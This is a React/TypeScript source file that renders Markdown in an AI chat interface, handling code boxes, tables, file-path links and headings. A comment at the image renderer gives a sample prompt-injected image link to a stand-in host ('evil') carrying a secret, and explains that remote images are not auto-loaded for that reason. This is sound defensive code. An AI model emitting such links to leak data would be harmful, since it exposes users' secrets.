import { createContext, memo, useContext, useRef, type ComponentProps } from 'react'
import ReactMarkdown, { type Components, type ExtraProps } from 'react-markdown'
import remarkGfm from 'remark-gfm'
import { fileName, linkedFile, splitPaths } from '@/host-sessions/file-names'
import { cn } from '@/lib/utils'
import { FileLink } from './chat-files'
import { WithCopy } from './copy-action'
import { folds } from './copying'
import { plainHtml } from './plain-html'

/** The text as it was written, for a table to find itself in. */
const Source = createContext('')

type Node = NonNullable<ExtraProps['node']>
const textOf = (n: Node | Node['children'][number]): string => ('value' in n ? n.value : 'children' in n ? n.children.map(textOf).join('') : '')

function Box({ node, children }: ComponentProps<'pre'> & ExtraProps) {
  const text = node ? textOf(node).replace(/\n$/, '') : ''
  const code = node?.children[0]
  const classes = code?.type === 'element' && Array.isArray(code.properties.className) ? code.properties.className.map(String) : []
  const language = classes.find((c) => c.startsWith('language-'))?.slice('language-'.length)
  return (
    <WithCopy label="Copy" what={() => ({ text })} className="mt-3">
      <pre
        className={cn(
          'overflow-x-auto rounded-lg border bg-surface-2 p-3 font-mono text-xs leading-relaxed pointer-coarse:pr-10',
          // a box without a language would look like code in a sentence
          '[&>code]:bg-transparent [&>code]:p-0 [&>code]:text-xs',
          folds(language, text) && 'whitespace-pre-wrap wrap-anywhere',
        )}
      >
        {children}
      </pre>
    </WithCopy>
  )
}

function Table({ node, children }: ComponentProps<'table'> & ExtraProps) {
  const source = useContext(Source)
  const table = useRef<HTMLTableElement>(null)
  const what = () => ({ text: source.slice(node?.position?.start.offset, node?.position?.end.offset), html: table.current ? plainHtml(table.current) : undefined })
  return (
    <WithCopy label="Copy table" what={what} onCorner className="mt-3">
      <div className="overflow-x-auto">
        <table ref={table} className="w-full border-collapse text-sm [&_td]:border [&_td]:px-2 [&_td]:py-1 [&_th]:border [&_th]:px-2 [&_th]:py-1 [&_th]:text-left">
          {children}
        </table>
      </div>
    </WithCopy>
  )
}

/** Marks the whole paths in what is said; those in code and in links are looked at there. */
function markPaths() {
  const walk = (parent: Pick<Node, 'children'>) => {
    parent.children = parent.children.flatMap((n): Node['children'] => {
      if (n.type === 'element' && !['a', 'code', 'pre'].includes(n.tagName)) walk(n)
      if (n.type !== 'text') return [n]
      return splitPaths(n.value).map((p) =>
        typeof p === 'string' ? { type: 'text', value: p } : { type: 'element', tagName: 'span', properties: { dataPath: p.name, dataLine: p.line }, children: [{ type: 'text', value: p.text }] },
      )
    })
  }
  return walk
}

function Path({ node, children }: ComponentProps<'span'> & ExtraProps) {
  const { dataPath, dataLine } = node?.properties ?? {}
  if (typeof dataPath !== 'string') return <span>{children}</span>
  return (
    <FileLink name={dataPath} line={typeof dataLine === 'number' ? dataLine : undefined}>
      {children}
    </FileLink>
  )
}

function Code({ children, className }: ComponentProps<'code'>) {
  if (className) return <code className={`${className} font-mono text-xs`}>{children}</code>
  const file = typeof children === 'string' ? fileName(children) : null
  return <code className="rounded bg-surface-2 px-1 py-0.5 font-mono text-[0.85em]">{file ? <FileLink {...file}>{children}</FileLink> : children}</code>
}

function Anchor({ children, href }: ComponentProps<'a'>) {
  const file = linkedFile(href)
  const link = (
    <a href={href} target="_blank" rel="noreferrer" className="text-brand underline underline-offset-2">
      {children}
    </a>
  )
  if (!file) return link
  // a name that isn't a file here leads nowhere; what begins with a slash can also be a page of SparkMan
  return (
    <FileLink {...file} otherwise={href!.startsWith('/') ? link : children} className="text-brand">
      {children}
    </FileLink>
  )
}

const components: Components = {
  p: ({ children }) => <p className="leading-relaxed [&:not(:first-child)]:mt-3">{children}</p>,
  a: Anchor,
  span: Path,
  ul: ({ children }) => <ul className="mt-2 list-disc space-y-1 pl-5">{children}</ul>,
  // an answer such as "57." is a list to Markdown: it has to keep its number, and room for it
  ol: ({ children, start }) => <ol start={start} className={`mt-2 list-decimal space-y-1 ${(start ?? 1) > 9 ? 'pl-8' : 'pl-5'}`}>{children}</ol>,
  h1: ({ children }) => <h3 className="mt-4 text-base font-semibold">{children}</h3>,
  h2: ({ children }) => <h3 className="mt-4 text-base font-semibold">{children}</h3>,
  h3: ({ children }) => <h4 className="mt-3 font-semibold">{children}</h4>,
  code: Code,
  pre: Box,
  table: Table,
  // Never auto-load remote images: a prompt-injected ![](https://evil/?d=secret) would leak data.
  img: ({ src, alt }) => <Anchor href={typeof src === 'string' ? src : undefined}>[image: {alt || 'link'}]</Anchor>,
  blockquote: ({ children }) => <blockquote className="mt-3 border-l-2 pl-3 text-muted-foreground">{children}</blockquote>,
}

/** A file has headings of its own, where an answer in a chat only has parts. */
const inDocument: Components = {
  ...components,
  h1: ({ children }) => <h1 className="mt-8 border-b pb-2 text-2xl font-semibold first:mt-0">{children}</h1>,
  h2: ({ children }) => <h2 className="mt-8 border-b pb-1.5 text-xl font-semibold first:mt-0">{children}</h2>,
  h3: ({ children }) => <h3 className="mt-6 text-base font-semibold">{children}</h3>,
  h4: ({ children }) => <h4 className="mt-5 font-semibold">{children}</h4>,
  hr: () => <hr className="my-6" />,
}

const PLUGINS = { remarkPlugins: [remarkGfm], rehypePlugins: [markPaths] }

/** Drawn again only when the text changes: that is most of the work in a long chat. */
export const Markdown = memo(function Markdown({ text, document = false }: { text: string; document?: boolean }) {
  return (
    <div className="text-sm max-md:text-[15px]">
      <Source value={text}>
        <ReactMarkdown {...PLUGINS} components={document ? inDocument : components}>
          {text}
        </ReactMarkdown>
      </Source>
    </div>
  )
})
